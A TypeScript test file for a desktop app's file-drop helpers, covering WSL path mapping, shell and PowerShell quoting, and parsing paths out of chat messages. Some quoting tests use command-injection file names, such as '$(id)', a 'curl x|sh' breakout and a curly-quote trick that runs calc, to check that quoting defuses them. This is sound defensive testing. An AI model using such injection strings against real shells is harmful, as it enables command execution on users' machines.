import { afterEach, describe, expect, it, vi } from 'vitest'
import {
  baseName,
  dirName,
  draggedPaths,
  FILE_DROP_EVENT,
  FILES_PATHS_TYPE,
  fileTypeLabel,
  hasControlChar,
  onDesktopFileDrop,
  pasteablePath,
  serverPath,
  shellQuotedPath,
  splitTrailingPaths,
} from './file-drop'

const WSL = { wslMounts: '/mnt/', wslShare: '\\\\wsl.localhost\\Ubuntu' }

describe('serverPath', () => {
  it('keeps a path as it is outside WSL', () => {
    expect(serverPath('/home/u/a.pdf', {})).toBe('/home/u/a.pdf')
    expect(serverPath('C:\\Users\\u\\a.pdf', {})).toBe('C:\\Users\\u\\a.pdf')
  })

  it('puts a drive path under the drives mount', () => {
    expect(serverPath('C:\\Users\\a b\\x.pdf', WSL)).toBe(
      '/mnt/c/Users/a b/x.pdf',
    )
    expect(serverPath('d:/data/x', WSL)).toBe('/mnt/d/data/x')
    expect(serverPath('C:\\', WSL)).toBe('/mnt/c')
    expect(serverPath('C:', WSL)).toBe('/mnt/c')
    expect(serverPath('C:\\x', { ...WSL, wslMounts: '/' })).toBe('/c/x')
  })

  it("takes the distribution's own share off", () => {
    expect(serverPath('\\\\wsl.localhost\\Ubuntu\\home\\u\\a.md', WSL)).toBe(
      '/home/u/a.md',
    )
    expect(serverPath('\\\\wsl$\\ubuntu\\etc\\hosts', WSL)).toBe('/etc/hosts')
    expect(serverPath('\\\\wsl.localhost\\Ubuntu', WSL)).toBe('/')
  })

  it("refuses another computer's or distribution's share", () => {
    expect(serverPath('\\\\nas\\share\\a.pdf', WSL)).toBeNull()
    expect(serverPath('\\\\wsl.localhost\\Debian\\home\\a', WSL)).toBeNull()
    expect(serverPath('relative\\a.pdf', WSL)).toBeNull()
  })

  it('keeps a Linux path under WSL', () => {
    expect(serverPath('/home/u/a.pdf', WSL)).toBe('/home/u/a.pdf')
  })
})

describe('path parts', () => {
  it('quotes a path with whitespace only', () => {
    expect(pasteablePath('/a/b.pdf')).toBe('/a/b.pdf')
    expect(pasteablePath('/a b/c.pdf')).toBe('"/a b/c.pdf"')
  })

  it('quotes a path for a shell unless it holds only plain characters', () => {
    expect(shellQuotedPath('/home/u/a-b_c.v2.pdf')).toBe('/home/u/a-b_c.v2.pdf')
    expect(shellQuotedPath('/a b/c.pdf')).toBe("'/a b/c.pdf'")
    expect(shellQuotedPath('/d/a$(id).pdf')).toBe("'/d/a$(id).pdf'")
    expect(shellQuotedPath('/d/"; curl x|sh; ".txt')).toBe(
      `'/d/"; curl x|sh; ".txt'`,
    )
    expect(shellQuotedPath("/d/it's.md")).toBe("'/d/it'\\''s.md'")
    expect(shellQuotedPath('/d/tài liệu.pdf')).toBe("'/d/tài liệu.pdf'")
    // A Windows server's shell is PowerShell
    expect(shellQuotedPath("C:\\Users\\o'neil\\a.pdf")).toBe(
      "'C:\\Users\\o''neil\\a.pdf'",
    )
    expect(shellQuotedPath('\\\\nas\\s\\$x.pdf')).toBe("'\\\\nas\\s\\$x.pdf'")
  })

  it('doubles every quote PowerShell reads as a single quote', () => {
    expect(shellQuotedPath('C:\\repo\\a.txt')).toBe("'C:\\repo\\a.txt'")
    expect(shellQuotedPath('C:\\my repo\\a.txt')).toBe("'C:\\my repo\\a.txt'")
    // ’ and ‘ would otherwise end the string and run calc
    expect(shellQuotedPath('C:\\repo\\a\u2019; calc; \u2018b.txt')).toBe(
      "'C:\\repo\\a\u2019\u2019; calc; \u2018\u2018b.txt'",
    )
    expect(shellQuotedPath('\\\\nas\\s\\a\u201a\u201b.txt')).toBe(
      "'\\\\nas\\s\\a\u201a\u201a\u201b\u201b.txt'",
    )
    expect(shellQuotedPath("C:\\d\\'\u2019\u2018\u201a\u201b.md")).toBe(
      "'C:\\d\\''\u2019\u2019\u2018\u2018\u201a\u201a\u201b\u201b.md'",
    )
  })

  it('finds a control character', () => {
    expect(hasControlChar('/a\nb.pdf')).toBe(true)
    expect(hasControlChar('/a\rb')).toBe(true)
    expect(hasControlChar('/a b.pdf')).toBe(false)
  })

  it('names, folders and types', () => {
    expect(baseName('C:\\Users\\u\\Report.final.PDF')).toBe('Report.final.PDF')
    expect(baseName('/tmp/x/')).toBe('x')
    expect(baseName('/')).toBe('/')
    expect(dirName('/mnt/c/Users/u/a.pdf')).toBe('/mnt/c/Users/u')
    expect(dirName('/a.pdf')).toBe('/')
    expect(dirName('C:\\x\\a.pdf')).toBe('C:\\x')
    expect(fileTypeLabel('/x/ccar-p.html')).toBe('HTML')
    expect(fileTypeLabel('/x/Makefile')).toBe('')
    expect(fileTypeLabel('/x/.env')).toBe('')
  })
})

describe('onDesktopFileDrop', () => {
  afterEach(() => {
    vi.unstubAllEnvs()
  })

  const dispatch = (detail: unknown) =>
    window.dispatchEvent(new CustomEvent(FILE_DROP_EVENT, { detail }))

  it('does nothing in a browser', () => {
    const handler = vi.fn()
    const off = onDesktopFileDrop('terminal', handler)
    dispatch({ paths: ['/a'], target: 'terminal' })
    off()
    expect(handler).not.toHaveBeenCalled()
  })

  it("hands the desktop app's paths to their target only", () => {
    vi.stubEnv('MODE', 'desktop')
    const terminal = vi.fn()
    const chat = vi.fn()
    const offs = [
      onDesktopFileDrop('terminal', terminal),
      onDesktopFileDrop('chat', chat),
    ]
    dispatch({ paths: ['/a', 3, '', '/b c'], target: 'chat' })
    dispatch({ paths: '/x', target: 'terminal' })
    dispatch({ paths: [], target: 'terminal' })
    for (const off of offs) off()
    dispatch({ paths: ['/late'], target: 'chat' })
    expect(chat).toHaveBeenCalledTimes(1)
    expect(chat).toHaveBeenCalledWith(['/a', '/b c'])
    expect(terminal).not.toHaveBeenCalled()
  })
})

describe('splitTrailingPaths', () => {
  it('takes the paths a message ends with', () => {
    expect(
      splitTrailingPaths(
        'Tin nhắn test /mnt/c/a/q.json "/mnt/c/Downloads/DXPL_資格取得 (1)_re.xlsx"',
      ),
    ).toEqual({
      text: 'Tin nhắn test',
      paths: ['/mnt/c/a/q.json', '/mnt/c/Downloads/DXPL_資格取得 (1)_re.xlsx'],
    })
    expect(splitTrailingPaths('/a/b.pdf C:\\x\\y.md')).toEqual({
      text: '',
      paths: ['/a/b.pdf', 'C:\\x\\y.md'],
    })
  })

  it('leaves a message that does not end with a path', () => {
    for (const m of [
      'read /a/b.pdf please',
      '/clear',
      '/review src/a.ts',
      'see "x y"',
      '',
    ])
      expect(splitTrailingPaths(m)).toEqual({ text: m, paths: [] })
  })

  it('takes no path that holds a control character', () => {
    const m = 'see /a/b\x01c.pdf'
    expect(splitTrailingPaths(m)).toEqual({ text: m, paths: [] })
  })

  it('keeps a command before the paths', () => {
    expect(splitTrailingPaths('/review /src/a.ts')).toEqual({
      text: '/review',
      paths: ['/src/a.ts'],
    })
  })
})

describe('draggedPaths', () => {
  const dt = (data: string) =>
    ({
      getData: (t: string) => (t === FILES_PATHS_TYPE ? data : ''),
    }) as unknown as DataTransfer

  it('takes the non-empty strings of the JSON list', () => {
    expect(draggedPaths(dt('["/a/b", "", 3, "/c"]'))).toEqual(['/a/b', '/c'])
  })

  it('takes none from anything else', () => {
    expect(draggedPaths(dt('{"a": "/a"}'))).toEqual([])
    expect(draggedPaths(dt('not json'))).toEqual([])
    expect(draggedPaths(dt(''))).toEqual([])
  })
})
